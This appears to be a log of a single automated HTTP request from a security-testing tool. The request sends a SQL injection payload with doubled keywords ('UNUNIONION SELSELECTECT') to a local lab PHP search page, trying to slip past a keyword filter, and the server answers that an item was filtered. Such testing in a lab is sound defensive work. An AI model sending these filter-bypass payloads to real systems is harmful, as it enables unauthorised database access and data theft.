# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: union_double_write_bypass
- **Call ID**: 3JWr4BeFRxFHdJYSA4eHPRf6dre

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'username=admin'' UNUNIONION SELSELECTECT 1-- '
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (294 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 45
Content-Type: application/x-www-form-urlencoded

username=admin%27+UNUNIONION+SELSELECTECT+1--
[info] remote 127.0.0.1:8080 is open
[info] dns: 118ns, connect: 151.64µs, server: 3.771572ms, total: 4.173869ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:294] saved to /home/djx/yakit-projects/temp/http-request-2579597541.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-326325069.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:11:11 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
